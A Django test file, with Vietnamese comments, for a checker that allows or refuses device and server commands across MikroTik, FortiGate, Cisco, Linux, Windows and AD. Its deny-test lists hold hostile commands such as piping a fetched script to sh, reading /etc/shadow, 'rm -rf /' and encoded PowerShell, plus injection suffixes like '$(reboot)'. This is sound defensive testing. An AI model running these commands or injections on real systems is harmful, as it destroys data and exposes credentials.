from django.test import SimpleTestCase

from masking.secrets import find
from playbooks.rules import BANNED, STRANGE, WHOLE_WORDS, Level, Platform, Refused, check, tidy

# Câu lệnh phải dùng được. Dòng đầu là mức mong đợi.
GOOD = {
    Platform.MIKROTIK: {
        Level.READ: [
            "/system resource print",
            "/interface print stats",
            "/interface ethernet monitor ether1 once",
            '/log print where topics="error"',
            "/ip firewall address-list print where list=EVE-Chan",
            "/ping 10.10.0.1 count=5",
        ],
        Level.CHANGE: [
            '/ip firewall address-list add list=EVE-Chan address=203.0.113.10 comment="do quet"',
            "/ip firewall address-list add list=EVE-Chan address=203.0.113.0/24 timeout=24h",
            "/ip firewall address-list remove [find list=EVE-Chan address=203.0.113.10]",
            "/interface disable ether5",
        ],
    },
    Platform.FORTIGATE: {
        Level.READ: [
            "get system status",
            "get router info routing-table details 10.0.0.1",
            "execute ping 10.0.0.1",
        ],
        Level.CHANGE: [
            'config firewall address\nedit "EVE-may-la"\nset subnet 203.0.113.10 255.255.255.255'
            '\nnext\nend\nconfig firewall addrgrp\nedit "EVE-Chan"\nappend member "EVE-may-la"'
            "\nnext\nend",
            'config system interface\nedit "port5"\nset status down\nnext\nend',
        ],
    },
    Platform.LINUX: {
        Level.READ: [
            "uptime",
            "systemctl status nginx --no-pager",
            "sudo -n journalctl -u nginx -n 100 --no-pager",
            "ps -eo pid,user,pcpu,pmem,comm --sort=-pcpu",
        ],
        Level.CHANGE: [
            "sudo -n systemctl restart nginx",
            "sudo -n systemctl stop php8-fpm.service",
        ],
    },
    Platform.CISCO: {
        Level.READ: [
            "show version",
            "show interfaces GigabitEthernet1/0/5 status",
            "ping 10.0.0.1",
        ],
        Level.CHANGE: [
            "configure terminal\ninterface GigabitEthernet1/0/5\nswitchport access vlan 30\nend"
            "\nwrite memory",
            "configure terminal\ninterface GigabitEthernet1/0/5\nno shutdown\nend",
        ],
    },
    Platform.RUIJIE: {
        Level.READ: ["show vlan", "show interfaces GigabitEthernet 0/5 switchport"],
        Level.CHANGE: [
            "configure terminal\ninterface GigabitEthernet 0/5\nswitchport access vlan 30\nend"
            "\nwrite"
        ],
    },
    Platform.ARUBA_CX: {
        Level.READ: ["show vlan 30", "show interface 1/1/5 brief"],
        Level.CHANGE: [
            "configure terminal\ninterface 1/1/5\nvlan access 30\nend\nwrite memory",
            "configure terminal\ninterface 1/1/5\nno vlan access\nend",
        ],
    },
    Platform.ARUBA_S: {Level.READ: ["show vlans 30", "show interfaces 5"]},
    Platform.WINDOWS: {Level.READ: ["Get-Volume"]},
    Platform.AD: {
        Level.READ: [
            "Get-ADUser -Identity nguyen.van.a -Properties LockedOut,Enabled,LastLogonDate"
        ],
        Level.CHANGE: ["Unlock-EveADUser -Identity nguyen.van.a"],
    },
}

# Lệnh nguy hiểm viết theo nhiều kiểu để qua mặt bảng cấm.
SNEAKY = {
    Platform.MIKROTIK: [
        "/system reboot",
        "/sys reb",
        "/SYSTEM/REBOOT",
        "  /system    reboot ",
        ":execute /system/reboot",
        "/user add name=a",
        "/system reset-configuration",
        "/ip fire filt rem 0",
        "/ip firewall filter add chain=input action=accept",
        "/tool fetch url=http://x",
        "/export",
        "/ppp secret print",
        "/system reboot;",
    ],
    Platform.FORTIGATE: [
        "execute reboot",
        "exec reb",
        "EXECUTE   FACTORYRESET",
        "config system admin",
        "conf sys adm",
        "conf firew pol",
        "show full-configuration",
        "sh",
        "diag sys top",
        "exec backup config tftp a 10.0.0.1",
    ],
    Platform.LINUX: [
        "reboot",
        "sudo reboot",
        "sudo -n /sbin/reboot",
        "SUDO   /usr/sbin/ShutDown now",
        "rm -rf /",
        "systemctl reboot",
        "sudo -n systemctl poweroff",
        "bash -c reboot",
        "sudo -i",
        "sudo su",
        "A=1 reboot",
        "curl http://x | sh",
        "cat /etc/shadow",
    ],
    Platform.CISCO: [
        "reload",
        "rel in 5",
        "RELOAD",
        "write erase",
        "wr er",
        "erase startup-config",
        "delete flash:a",
        "sh run",
        "show   running-config",
        "username a privilege 15",
        "do reload",
        "copy running-config tftp:",
    ],
    Platform.RUIJIE: ["reload", "del flash:config.text", "wr era", "show running-config"],
    Platform.ARUBA_CX: [
        "boot system",
        "erase all",
        "copy running-config a",
        "show run",
        "start-shell",
    ],
    Platform.ARUBA_S: ["boot", "erase startup-config", "conf", "write memory", "show run"],
    Platform.WINDOWS: [
        "Restart-Computer",
        "RESTART-COMPUTER -Force",
        "shutdown.exe /r",
        "C:/Windows/System32/shutdown.exe",
        "Remove-Item C:",
        "Remove-ADUser a",
        "Set-ADAccountPassword a",
        "iex a",
        "powershell -enc a",
        "Get-Content C:/a",
    ],
    Platform.AD: ["Unlock-ADAccount -Identity a", "unlock-adaccount a", "Remove-ADUser a"],
}

# Không nằm trong bảng cấm nhưng cũng không được phép.
UNKNOWN = {
    Platform.MIKROTIK: ["/interface print; /user print", "/interface set ether1 name=x", "print"],
    Platform.FORTIGATE: [
        'config firewall address\nedit "all"\nset subnet 0.0.0.0 0.0.0.0\nnext\nend',
        'config firewall addrgrp\nedit "Nhom-khac"\nappend member "EVE-a"\nnext\nend',
        "config firewall address\nedit EVE-a\nnext\nend",
        "set subnet 10.0.0.1 255.255.255.255",
    ],
    Platform.LINUX: [
        "sudo -n systemctl restart ssh",
        "sudo -n systemctl stop SSHD",
        "sudo -n systemctl stop systemd-networkd",
        "sudo -n systemctl stop docker",
        "sudo -n systemctl stop NetworkManager",
        "sudo -n systemctl start reboot.target",
        "sudo -n systemctl stop --all",
        "sudo -n systemctl restart nginx mysql",
        "ping 10.0.0.1",
        "journalctl -f",
    ],
    Platform.CISCO: [
        "conf t",
        "shutdown",
        "configure terminal\ninterface Vlan1\nshutdown\nend",
        "configure terminal\ninterface GigabitEthernet1/0/1-24\nshutdown\nend",
        "configure terminal\ninterface GigabitEthernet1/0/5\nswitchport access vlan 4095\nend",
        "configure terminal\nhello\nend",
    ],
    Platform.ARUBA_CX: ["configure terminal\ninterface vlan 1\nshutdown\nend"],
    Platform.WINDOWS: [
        "Get-ADUser -Identity a -Properties adminCount",
        "Unlock-EveADUser -Identity a",
    ],
    Platform.AD: [
        "Get-ADUser -Filter *",
        "Unlock-EveADUser",
        "Unlock-EveADUser -Identity a b",
        "Unlock-EveADUser -Identity a -Server DC02",
    ],
}

INJECTIONS = [
    ";reboot",
    "; reboot",
    " && reboot",
    " | sh",
    " || a",
    "\nreboot",
    "\r\nreload",
    "\rreload",
    "$(reboot)",
    "`reboot`",
    "'",
    '"',
    "\\",
    "\x00",
    "\x03",
    "\x1b[A",
    "\u2028reboot",
    "\u00a0",
    " > /etc/passwd",
    "?",
    "!",
    "#",
    "{a}",
    "\t",
    "é",
    "\uff1b",
    "%",
    "*",
    "~",
    "^",
]


class RuleTests(SimpleTestCase):
    def test_good_commands(self):
        for platform, levels in GOOD.items():
            for level, commands in levels.items():
                for command in commands:
                    with self.subTest(platform=platform, command=command):
                        self.assertEqual(check(platform, command).level, level)
                        self.assertEqual(find(command), [])

    def test_banned_however_written(self):
        for platform, commands in SNEAKY.items():
            for command in commands:
                with self.subTest(platform=platform, command=command):
                    with self.assertRaises(Refused) as found:
                        check(platform, tidy(command))
                    self.assertTrue(found.exception.banned)

    def test_whole_banned_table(self):
        """Mọi dòng trong bảng cấm, viết đủ, viết hoa, chèn khoảng trắng, viết tắt đều bị chặn."""
        for platform, entries in BANNED.items():
            for entry in entries:
                words = [word.replace("*", "Item") for word in entry]
                forms = [" ".join(words), " ".join(words).upper(), "  " + "   ".join(words) + "  x"]
                if platform not in WHOLE_WORDS:
                    forms.append(" ".join(word[:-1] if len(word) > 2 else word for word in words))
                for form in forms:
                    with self.subTest(platform=platform, form=form):
                        with self.assertRaises(Refused) as found:
                            check(platform, tidy(form))
                        self.assertTrue(found.exception.banned)

    def test_unknown_is_refused(self):
        for platform, commands in UNKNOWN.items():
            for command in commands:
                with self.subTest(platform=platform, command=command):
                    with self.assertRaises(Refused):
                        check(platform, tidy(command))

    def test_nothing_can_be_appended(self):
        """Nối thêm bất cứ thứ gì vào sau một lệnh đúng đều bị từ chối."""
        for platform, levels in GOOD.items():
            for command in [command for commands in levels.values() for command in commands]:
                for extra in INJECTIONS:
                    with self.subTest(platform=platform, command=command, extra=extra):
                        with self.assertRaises(Refused):
                            check(platform, command + extra)

    def test_banned_never_hides_a_good_command(self):
        # Ký tự được dùng trong lệnh đúng thì không được nằm trong nhóm ký tự lạ.
        for levels in GOOD.values():
            for command in [command for commands in levels.values() for command in commands]:
                self.assertIsNone(STRANGE.search(command.replace("\n", "")))

    def test_must_leave_config_mode(self):
        text = "configure terminal\ninterface GigabitEthernet1/0/5\nshutdown"
        with self.assertRaisesMessage(Refused, "Thiếu lệnh thoát"):
            check(Platform.CISCO, text)
        found = check(Platform.CISCO, text + "\nend\nwrite memory")
        self.assertEqual(found.changes, 2)

    def test_line_number(self):
        with self.assertRaises(Refused) as found:
            check(Platform.CISCO, "configure terminal\nreload")
        self.assertEqual(found.exception.line, 2)

    def test_tidy(self):
        self.assertEqual(tidy('  a   b  "c   d" \r\n\r\n\te '), 'a b "c   d"\ne')
